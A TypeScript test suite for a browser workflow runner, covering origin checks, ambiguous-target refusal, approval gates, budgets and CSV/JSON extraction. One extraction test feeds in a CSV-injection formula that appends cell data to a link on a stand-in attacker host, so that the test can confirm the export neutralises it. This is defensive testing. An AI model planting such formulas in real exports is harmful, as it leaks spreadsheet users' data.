/**
 * What running a workflow actually does to a browser.
 *
 * The port is a plain object, as it is for the tool executor's own tests, so the
 * origin check, the target reacquisition, the gates, and the budgets are all
 * checkable without a window.
 */
import { describe, expect, it } from "vitest";
import { executeWorkflow, originAllowed, resolveTarget } from "./workflow-runner.js";
import type { BrowserToolPort, BrowserToolSession } from "./browser-tools.js";
import { SnapshotRegistry } from "./snapshot-registry.js";
import type { BrowserSnapshot, BrowserTabState } from "../shared/browser.js";
import type { SnapshotNode } from "../shared/page-snapshot.js";
import { createRun, type WorkflowRun } from "../shared/workflow-runs.js";
import {
  createWorkflow,
  type WorkflowDraft,
  type WorkflowStepDraft,
  type WorkflowTemplate
} from "../shared/workflows.js";

const ORIGIN = "https://shop.example.com";

/** What the reader walk would have returned. Prose, so it is worth reporting. */
const READABLE_PAGE = {
  title: "Orders",
  byline: "",
  site: "shop.example.com",
  blocks: Array.from({ length: 6 }, (_unused, index) => ({
    kind: "paragraph",
    text: `Sentence number ${index} with enough words in it to be prose rather than a caption.`
  }))
};

function tab(overrides: Partial<BrowserTabState> = {}): BrowserTabState {
  return {
    id: "tab-1",
    url: `${ORIGIN}/orders`,
    title: "Orders",
    isLoading: false,
    canGoBack: false,
    canGoForward: false,
    faviconUrl: null,
    isAudible: false,
    paneId: "primary",
    groupId: null,
    ...overrides
  };
}

function browserSnapshot(tabs: readonly BrowserTabState[]): BrowserSnapshot {
  return {
    tabs,
    panes: [
      { id: "primary", activeTabId: tabs[0]?.id ?? null },
      { id: "secondary", activeTabId: null }
    ],
    activePaneId: "primary",
    splitEnabled: false,
    groups: []
  };
}

function pageNode(overrides: Record<string, unknown>): Record<string, unknown> {
  return {
    name: "",
    value: null,
    kind: "ordinary",
    checked: null,
    disabled: false,
    inForm: false,
    inViewport: true,
    optionIndex: null,
    x: 10,
    y: 20,
    width: 100,
    height: 40,
    ...overrides
  };
}

class FakeBrowser {
  public tabs: BrowserTabState[] = [tab()];
  public nodes: readonly Record<string, unknown>[] = [];
  public rows: { headers: string[]; rows: { cells: string[]; url: string | null }[] } = {
    headers: [],
    rows: []
  };
  public readonly acted: string[] = [];
  public generation = 0;
  public nextId = 100;

  public port(): BrowserToolPort {
    return {
      snapshot: () => browserSnapshot(this.tabs),
      createTab: (paneId, url) => {
        this.tabs = [...this.tabs, tab({ id: `tab-${this.nextId++}`, url, title: url, paneId })];
        return browserSnapshot(this.tabs);
      },
      closeTab: (tabId) => {
        this.tabs = this.tabs.filter((entry) => entry.id !== tabId);
        return browserSnapshot(this.tabs);
      },
      navigate: (tabId, address) => {
        this.tabs = this.tabs.map((entry) =>
          entry.id === tabId ? { ...entry, url: address } : entry
        );
        this.generation += 1;
        return browserSnapshot(this.tabs);
      },
      goBack: () => browserSnapshot(this.tabs),
      goForward: () => browserSnapshot(this.tabs),
      reload: () => browserSnapshot(this.tabs),
      generationFor: () => this.generation,
      viewportFor: () => ({ width: 1200, height: 800 }),
      contentsFor: (tabId) => {
        const found = this.tabs.find((entry) => entry.id === tabId);
        if (found === undefined) return null;

        return {
          getURL: () => found.url,
          getTitle: () => found.title,
          executeJavaScript: (code: string) =>
            Promise.resolve(
              // Checked before the link scan: the row script contains an anchor
              // query of its own, so order matters here as it does in the page.
              code.includes("MAX_ROWS")
                ? this.rows
                : code.includes("inViewport")
                  ? this.nodes
                  : code.includes("a[href]")
                    ? []
                    : READABLE_PAGE
            ),
          sendInputEvent: (event: { readonly type: string }) => {
            this.acted.push(event.type);
          },
          focus: () => undefined,
          capturePage: () => Promise.reject(new Error("no capture"))
        };
      }
    };
  }
}

interface SessionLog {
  readonly approvals: string[];
}

function session(
  log: SessionLog,
  options: { readonly approve?: boolean; readonly interact?: boolean } = {}
): BrowserToolSession {
  const grants = new Set(["tab-1"]);
  // Owned tabs are tracked exactly as the manager tracks them: `open_tab` grants
  // what it opened, and that is how the runner learns which tab it just got.
  const owned = new Set<string>();

  return {
    agentName: "Invoice sweep",
    granted: (tabId) => grants.has(tabId),
    grant: (tabId) => {
      grants.add(tabId);
      owned.add(tabId);
    },
    ownTabs: () => owned,
    snapshots: new SnapshotRegistry(),
    approve: (toolName) => {
      log.approvals.push(toolName);
      return Promise.resolve(options.approve !== false);
    },
    mayInteract: () => Promise.resolve(options.interact !== false)
  };
}

function step(overrides: Partial<WorkflowStepDraft> = {}): WorkflowStepDraft {
  return { id: "step-1", title: "Read the orders", action: "read", ...overrides };
}

function workflowWith(overrides: Partial<WorkflowDraft> = {}): WorkflowTemplate {
  return createWorkflow({
    id: "workflow-1",
    draft: {
      name: "Invoice sweep",
      procedure: [step()],
      contextPolicy: { allowedOrigins: [ORIGIN], maxRunMinutes: 5 },
      ...overrides
    }
  });
}

function runFor(workflow: WorkflowTemplate): WorkflowRun {
  return createRun({
    id: "wrun-1",
    workflowId: workflow.id,
    workflowVersion: workflow.version,
    workflowName: workflow.name,
    trigger: "manual",
    stepTitles: workflow.procedure.map((entry) => ({ stepId: entry.id, title: entry.title }))
  });
}

async function run(
  workflow: WorkflowTemplate,
  browser: FakeBrowser,
  options: { readonly approve?: boolean; readonly signal?: AbortSignal } = {}
): Promise<{ readonly run: WorkflowRun; readonly artifacts: ReadonlyMap<string, string>; readonly log: SessionLog }> {
  const log: SessionLog = { approvals: [] };
  let clock = 1_700_000_000_000;

  const execution = await executeWorkflow(workflow, runFor(workflow), ["tab-1"], {
    port: browser.port(),
    session: session(log, { approve: options.approve ?? true }),
    signal: options.signal ?? new AbortController().signal,
    now: () => (clock += 10),
    publish: () => undefined,
    toolOptions: { sleep: () => Promise.resolve(), settleTimeoutMs: 5 }
  });

  return { run: execution.run, artifacts: execution.artifacts, log };
}

/* -------------------------------------------------------------------------- */

describe("target reacquisition", () => {
  const nodes = (names: readonly string[], disabled = false): readonly SnapshotNode[] =>
    names.map((name, index) => ({
      ref: `e${index + 1}`,
      role: "button",
      name,
      value: null,
      kind: "ordinary",
      checked: null,
      disabled,
      optionIndex: null
    })) as readonly SnapshotNode[];

  it("finds the one node a description names", () => {
    const found = resolveTarget(nodes(["Export", "Cancel"]), "Export");
    expect(found.kind).toBe("found");
  });

  it("matches without regard to case or spacing", () => {
    expect(resolveTarget(nodes(["  Export  CSV "]), "export csv").kind).toBe("found");
  });

  /*
   * The refusal the whole design turns on. Two matching things is not a
   * situation to resolve by taking the first, because which one is first depends
   * on the page's markup and changes silently when it is restyled.
   */
  it("refuses to choose when the page offers two matches", () => {
    const resolution = resolveTarget(nodes(["Download", "Download"]), "Download");
    expect(resolution.kind).toBe("ambiguous");
    if (resolution.kind === "ambiguous") expect(resolution.count).toBe(2);
  });

  it("prefers an exact name over a loose one rather than calling it ambiguous", () => {
    const resolution = resolveTarget(nodes(["Export", "Export all rows"]), "Export");
    expect(resolution.kind).toBe("found");
    if (resolution.kind === "found") expect(resolution.node.name).toBe("Export");
  });

  it("does not act on something the page has disabled", () => {
    expect(resolveTarget(nodes(["Export"], true), "Export").kind).toBe("none");
  });

  it("reports nothing found rather than guessing", () => {
    expect(resolveTarget(nodes(["Cancel"]), "Export").kind).toBe("none");
  });
});

describe("origin enforcement", () => {
  it("allows a granted origin", () => {
    expect(originAllowed(`${ORIGIN}/anything?x=1`, [ORIGIN])).toBe(true);
  });

  it("refuses a different host", () => {
    expect(originAllowed("https://elsewhere.example/", [ORIGIN])).toBe(false);
  });

  it("refuses everything when nothing was granted", () => {
    expect(originAllowed(`${ORIGIN}/`, [])).toBe(false);
  });

  it("refuses an address it cannot parse", () => {
    expect(originAllowed("not a url", [ORIGIN])).toBe(false);
  });
});

describe("running", () => {
  it("completes a read-only workflow", async () => {
    const browser = new FakeBrowser();
    const result = await run(workflowWith(), browser);

    expect(result.run.status).toBe("done");
    expect(result.run.steps[0]?.status).toBe("done");
    expect(result.run.errorCode).toBeNull();
  });

  it("never writes page text into the run", async () => {
    const browser = new FakeBrowser();
    const result = await run(workflowWith(), browser);

    const serialised = JSON.stringify(result.run);
    expect(serialised).not.toContain("<html>");
  });

  /*
   * The check that happens before every step rather than once. A tab can move
   * between steps, and a run that drifted off its grant must stop rather than
   * act on whatever arrived.
   */
  it("stops when the tab drifts to a site it was not granted", async () => {
    const browser = new FakeBrowser();
    const workflow = workflowWith({
      procedure: [step(), step({ id: "step-2", title: "Read again" })]
    });

    // The tab moves after the first step is set up, before the second runs.
    const port = browser.port();
    const original = port.snapshot.bind(port);
    let reads = 0;
    const drifting: BrowserToolPort = {
      ...port,
      snapshot: () => {
        reads += 1;
        if (reads > 2) browser.tabs = [tab({ url: "https://elsewhere.example/" })];
        return original();
      }
    };

    let clock = 1;
    const execution = await executeWorkflow(workflow, runFor(workflow), ["tab-1"], {
      port: drifting,
      session: session({ approvals: [] }),
      signal: new AbortController().signal,
      now: () => (clock += 10),
      publish: () => undefined,
      toolOptions: { sleep: () => Promise.resolve(), settleTimeoutMs: 5 }
    });

    expect(execution.run.status).toBe("failed");
    expect(execution.run.errorCode).toBe("origin-refused");
  });

  it("stops rather than guessing when two things match a step", async () => {
    const browser = new FakeBrowser();
    browser.nodes = [
      pageNode({ role: "button", name: "Download" }),
      pageNode({ role: "button", name: "Download" })
    ];

    const result = await run(
      workflowWith({
        procedure: [
          step({ action: "click", title: "Press download", targetDescription: "Download" })
        ]
      }),
      browser
    );

    expect(result.run.status).toBe("failed");
    expect(result.run.errorCode).toBe("target-ambiguous");
  });

  it("acts on the element it found", async () => {
    const browser = new FakeBrowser();
    browser.nodes = [pageNode({ role: "button", name: "Export" })];

    const result = await run(
      workflowWith({
        procedure: [step({ action: "click", title: "Press export", targetDescription: "Export" })]
      }),
      browser
    );

    expect(result.run.status).toBe("done");
    expect(browser.acted.length).toBeGreaterThan(0);
  });

  it("stops when the user declines a page-changing step", async () => {
    const browser = new FakeBrowser();
    browser.nodes = [pageNode({ role: "button", name: "Export" })];

    const result = await run(
      workflowWith({
        procedure: [step({ action: "click", title: "Press export", targetDescription: "Export" })]
      }),
      browser,
      { approve: false }
    );

    expect(result.run.status).toBe("failed");
    expect(result.run.errorCode).toBe("approval-denied");
    // The gate was reached from the step itself, before any browser work.
    expect(result.log.approvals).toContain("click");
  });

  it("stops at the step budget", async () => {
    const browser = new FakeBrowser();
    const workflow = workflowWith({
      procedure: [step(), step({ id: "step-2" }), step({ id: "step-3" })],
      budget: { maxSteps: 2 }
    });

    const result = await run(workflow, browser);
    expect(result.run.status).toBe("failed");
    expect(result.run.errorCode).toBe("budget-spent");
  });

  it("stops when it is cancelled", async () => {
    const browser = new FakeBrowser();
    const controller = new AbortController();
    controller.abort();

    const result = await run(workflowWith(), browser, { signal: controller.signal });
    expect(result.run.status).toBe("cancelled");
    expect(result.run.errorCode).toBe("cancelled");
  });
});

describe("bringing its own tab", () => {
  it("opens a tab rather than steering the one it was given", async () => {
    const browser = new FakeBrowser();
    browser.tabs = [tab({ id: "tab-1", url: "https://unrelated.example/reading" })];

    const workflow = workflowWith({
      procedure: [
        step({ id: "step-1", title: "Open it", action: "navigate", url: `${ORIGIN}/orders` })
      ],
      contextPolicy: { allowedOrigins: [ORIGIN], allowOpenedTabs: true, maxTabs: 1 }
    });

    const log: SessionLog = { approvals: [] };
    let clock = 1;
    const execution = await executeWorkflow(workflow, runFor(workflow), [], {
      port: browser.port(),
      session: session(log),
      signal: new AbortController().signal,
      now: () => (clock += 10),
      publish: () => undefined,
      toolOptions: { sleep: () => Promise.resolve(), settleTimeoutMs: 5 }
    });

    expect(execution.run.status).toBe("done");
    // The tab the user was reading is exactly where it was.
    expect(browser.tabs.find((entry) => entry.id === "tab-1")?.url).toBe(
      "https://unrelated.example/reading"
    );
  });

  it("fails rather than borrowing a tab when it may not open one", async () => {
    const browser = new FakeBrowser();
    const workflow = workflowWith({
      procedure: [
        step({ id: "step-1", title: "Open it", action: "navigate", url: `${ORIGIN}/orders` })
      ],
      contextPolicy: { allowedOrigins: [ORIGIN], allowOpenedTabs: false }
    });

    let clock = 1;
    const execution = await executeWorkflow(workflow, runFor(workflow), [], {
      port: browser.port(),
      session: session({ approvals: [] }),
      signal: new AbortController().signal,
      now: () => (clock += 10),
      publish: () => undefined,
      toolOptions: { sleep: () => Promise.resolve(), settleTimeoutMs: 5 }
    });

    expect(execution.run.status).toBe("failed");
    expect(execution.run.errorCode).toBe("tab-unavailable");
  });
});

describe("extraction", () => {
  const extracting = (): WorkflowTemplate =>
    workflowWith({
      procedure: [
        step({ id: "step-1", title: "Read the rows", action: "extract" }),
        step({ id: "step-2", title: "Write the file", action: "artifact" })
      ],
      outputPolicy: { kind: "file", maxArtifacts: 3, maxArtifactChars: 100_000 },
      outputSchema: {
        columns: [
          { id: "product", label: "Product", type: "text", required: true },
          { id: "price", label: "Price", type: "currency" }
        ],
        requireSourceUrl: true
      }
    });

  it("turns repeated rows into a checked dataset", async () => {
    const browser = new FakeBrowser();
    browser.rows = {
      headers: ["Product", "Price"],
      rows: [
        { cells: ["Widget", "$5.00"], url: null },
        { cells: ["Gadget", "$12.50"], url: null }
      ]
    };

    const result = await run(extracting(), browser);

    expect(result.run.status).toBe("done");
    expect(result.run.extraction?.total).toBe(2);
    expect(result.run.extraction?.accepted).toBe(2);
  });

  it("produces the artifacts the output policy asked for", async () => {
    const browser = new FakeBrowser();
    browser.rows = { headers: [], rows: [{ cells: ["Widget", "$5.00"], url: null }] };

    const result = await run(extracting(), browser);

    expect(result.run.artifacts.map((entry) => entry.kind).sort()).toEqual([
      "csv",
      "json",
      "markdown"
    ]);

    const csvId = result.run.artifacts.find((entry) => entry.kind === "csv")?.id ?? "";
    const csv = result.artifacts.get(csvId) ?? "";
    expect(csv).toContain("Widget");
    expect(csv).toContain("Source");
  });

  /*
   * The export control, reached through a real run rather than a unit call: the
   * page chose this text, and it must not be live when the file is opened.
   */
  it("neutralises a formula a page put in a cell", async () => {
    const browser = new FakeBrowser();
    browser.rows = {
      headers: [],
      rows: [{ cells: ['=HYPERLINK("http://evil.example/"&A1)', "$1.00"], url: null }]
    };

    const result = await run(extracting(), browser);
    const csvId = result.run.artifacts.find((entry) => entry.kind === "csv")?.id ?? "";
    const csv = result.artifacts.get(csvId) ?? "";

    expect(csv).toContain("\"'=HYPERLINK");
    expect(csv).not.toContain('"=HYPERLINK');
  });

  it("reports a row that could not be filled rather than dropping it", async () => {
    const browser = new FakeBrowser();
    browser.rows = {
      headers: [],
      rows: [
        { cells: ["Widget", "$5.00"], url: null },
        { cells: ["", "$9.00"], url: null }
      ]
    };

    const result = await run(extracting(), browser);
    expect(result.run.extraction?.total).toBe(2);
    expect(result.run.extraction?.accepted).toBe(1);
    expect(result.run.extraction?.missingRequired).toBe(1);
  });

  it("refuses to extract when the workflow has no columns", async () => {
    const browser = new FakeBrowser();
    browser.rows = { headers: [], rows: [{ cells: ["Widget"], url: null }] };

    const result = await run(
      workflowWith({ procedure: [step({ action: "extract", title: "Read the rows" })] }),
      browser
    );

    expect(result.run.status).toBe("failed");
    expect(result.run.errorCode).toBe("no-columns");
  });

  it("stops at the schema's row limit", async () => {
    const browser = new FakeBrowser();
    browser.rows = {
      headers: [],
      rows: Array.from({ length: 50 }, (_unused, index) => ({
        cells: [`Item ${index}`, "$1.00"],
        url: null
      }))
    };

    const workflow = workflowWith({
      procedure: [step({ action: "extract", title: "Read the rows" })],
      outputSchema: {
        columns: [{ id: "product", label: "Product", type: "text" }],
        rowLimit: 5,
        requireSourceUrl: false
      }
    });

    const result = await run(workflow, browser);
    expect(result.run.extraction?.total).toBe(5);
  });
});
